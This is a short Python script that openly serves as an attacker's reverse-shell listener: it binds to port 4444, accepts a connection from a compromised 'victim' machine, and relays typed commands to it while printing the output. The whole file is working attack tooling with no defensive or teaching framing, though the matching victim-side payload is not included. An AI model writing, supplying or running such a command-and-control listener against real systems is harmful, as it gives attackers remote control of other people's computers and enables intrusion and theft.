import socket

# Attacker's IP and chosen Port
SERVER_IP = "0.0.0.0" # Listens on all available interfaces
PORT = 4444

def start_listener():
    # Create a socket
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((SERVER_IP, PORT))
    server.listen(1)
    
    print(f"[*] Listening for incoming reverse shells on port {PORT}...")
    client_socket, client_address = server.accept()
    print(f"[+] Connection established from {client_address}!")
    
    while True:
        # Get command from the attacker
        command = input("Shell> ")
        if command.lower() in ['exit', 'quit']:
            client_socket.send(b'exit')
            break
            
        if command.strip() != "":
            # Send command to victim
            client_socket.send(command.encode())
            # Receive and print the output from victim
            response = client_socket.recv(4096).decode()
            print(response)
            
    client_socket.close()
    server.close()

if __name__ == "__main__":
    start_listener()